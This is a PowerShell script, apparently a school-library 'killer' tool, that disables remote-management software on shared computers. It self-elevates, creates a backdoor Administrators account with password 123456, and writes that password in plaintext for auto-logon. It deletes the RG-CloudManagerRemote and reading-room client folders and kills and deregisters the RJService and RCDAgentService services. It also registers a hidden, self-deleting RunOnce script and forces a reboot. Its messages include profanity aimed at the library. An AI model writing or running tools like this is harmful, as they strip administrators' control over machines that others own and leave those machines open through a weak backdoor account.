# HFKiller.ps1 - By Zxi2233 & Harry20120330
# 转换自 kill.bat

# ---------------------------
# 1. 提升管理员权限
# ---------------------------
$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host "正在请求管理员权限..." -ForegroundColor Yellow
    Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

Write-Host "[OK] 已获得管理员权限" -ForegroundColor Green
Write-Host "操你妈的华附阅览室" -ForegroundColor Red
Write-Host ""

# ---------------------------
# 2. 创建/配置 admin 账户
# ---------------------------
Write-Host "========== 创建admin账户 ==========" -ForegroundColor Cyan
$username = "admin"
$passwordPlain = "123456"
$securePassword = ConvertTo-SecureString $passwordPlain -AsPlainText -Force

Write-Host "[1/3] 检查admin账户是否存在..."
$user = Get-LocalUser -Name $username -ErrorAction SilentlyContinue
if ($user) {
    Write-Host "[OK] 重置admin账户密码"
    $user | Set-LocalUser -Password $securePassword
} else {
    Write-Host "创建admin账户"
    New-LocalUser -Name $username -Password $securePassword -PasswordNeverExpires | Out-Null
}

Write-Host "[2/3] 将admin添加为管理员..."
Add-LocalGroupMember -Group "Administrators" -Member $username -ErrorAction SilentlyContinue

Write-Host "[3/3] 设置admin账户永不过期..."
Set-LocalUser -Name $username -PasswordNeverExpires $true
Write-Host ""

# ---------------------------
# 3. 设置自动登录
# ---------------------------
Write-Host "========== 设置admin账号自动登录 ==========" -ForegroundColor Cyan
$winlogonPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
Set-ItemProperty -Path $winlogonPath -Name "AutoAdminLogon" -Value "1"
Set-ItemProperty -Path $winlogonPath -Name "DefaultUserName" -Value $username
Set-ItemProperty -Path $winlogonPath -Name "DefaultPassword" -Value $passwordPlain
Set-ItemProperty -Path $winlogonPath -Name "AutoLogonCount" -Value 1
Write-Host "[OK] 自动登录已启用，下次重启将自动以admin账户登录" -ForegroundColor Green
Write-Host ""

# ---------------------------
# 4. 第一次清理
# ---------------------------
Write-Host "========== First Clean ==========" -ForegroundColor Cyan

Write-Host "[1/6] 清理键盘映射注册表..."
Remove-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Keyboard Layout" -Name "Scancode Map" -ErrorAction SilentlyContinue

Write-Host "[2/6] 清理 RG-CloudManagerRemote 配置..."
$launcherIni = "C:\Program Files (x86)\RG-CloudManagerRemote\Launcher.ini"
if (Test-Path $launcherIni) { Remove-Item $launcherIni -Force }

$foldersToNuke = @(
    "C:\ReadingRoomClient",
    "C:\Program Files (x86)\RCC-Guest-Tool",
    "C:\Program Files (x86)\RG-APPL"
)

$step = 3
foreach ($folder in $foldersToNuke) {
    Write-Host "[$step/6] 删除 $folder..."
    if (Test-Path $folder) {
        takeown /f $folder /r /d y | Out-Null
        icacls $folder /grant administrators:F /t | Out-Null
        Remove-Item $folder -Recurse -Force -ErrorAction SilentlyContinue
    } else {
        Write-Host "[SKIP] $folder 不存在" -ForegroundColor DarkGray
    }
    $step++
}

Write-Host "[$step/6] 停止 RJService 服务..."
Stop-Service -Name "RJService" -Force -ErrorAction SilentlyContinue
Set-Service -Name "RJService" -StartupType Disabled -ErrorAction SilentlyContinue
$step++

Write-Host "[$step/6] 清理 RCDAgentService 服务及注册表..."
Stop-Service -Name "RCDAgentService" -Force -ErrorAction SilentlyContinue
Set-Service -Name "RCDAgentService" -StartupType Disabled -ErrorAction SilentlyContinue
Remove-Item -Path "HKLM:\SYSTEM\ControlSet001\Services\RCDAgentService" -Recurse -Force -ErrorAction SilentlyContinue
Write-Host "[OK] RCDAgentService 已停止、禁用并删除注册表项" -ForegroundColor Green
Write-Host ""

# ---------------------------
# 5. 创建二次清理脚本
# ---------------------------
Write-Host "========== 创建二次清理脚本 ==========" -ForegroundColor Cyan
$workDir = "$env:TEMP\ERoomCleaner"
if (-not (Test-Path $workDir)) { New-Item -ItemType Directory -Path $workDir | Out-Null }

$retryScript = Join-Path $workDir "Cleaner_Retry.ps1"
# 使用 Here-String 生成二次清理脚本，注意用反引号转义 $ 符号以防当前脚本提前展开变量
$retryContent = @"
# Fucker HFLibrary - Retry Script
`$folders = @("C:\ReadingRoomClient", "C:\Program Files (x86)\RG-CloudManagerRemote", "C:\Program Files (x86)\RCC-Guest-Tool", "C:\Program Files (x86)\RG-APPL")
foreach (`$f in `$folders) { 
    if (Test-Path `$f) { Remove-Item `$f -Recurse -Force -ErrorAction SilentlyContinue } 
}

Stop-Service -Name "RJService" -Force -ErrorAction SilentlyContinue
Set-Service -Name "RJService" -StartupType Disabled -ErrorAction SilentlyContinue
Stop-Process -Name "RJService" -Force -ErrorAction SilentlyContinue

Remove-Item -Path "HKLM:\SYSTEM\ControlSet001\Services\RCDAgentService" -Recurse -Force -ErrorAction SilentlyContinue

# 自我销毁
Remove-Item -LiteralPath `$PSCommandPath -Force
"@
Set-Content -Path $retryScript -Value $retryContent -Encoding UTF8
Write-Host "[OK] 二次清理脚本已创建: $retryScript" -ForegroundColor Green
Write-Host ""

# ---------------------------
# 6. 注册 RunOnce
# ---------------------------
Write-Host "========== 注册开机启动项 ==========" -ForegroundColor Cyan
$runOnceKey = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"
$runOnceValue = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$retryScript`""
Set-ItemProperty -Path $runOnceKey -Name "CleanRemaining" -Value $runOnceValue
Write-Host ""

# ---------------------------
# 7. 自动重启
# ---------------------------
Write-Host "========== Success ==========" -ForegroundColor Green
Write-Host "admin 密码：123456"
Write-Host "RJService 及 RCDAgentService 服务已被禁用"
Write-Host "重启后将自动进行第二次清理OwO"
Write-Host ""
Write-Host "妈妈再也不怕我被管理员远程关机啦！"
Write-Host "项目地址：https://github.com/Harry20120330/HFKiller"
Write-Host ""
Write-Host "3秒后自动重启..."
Start-Sleep -Seconds 3
Restart-Computer -Force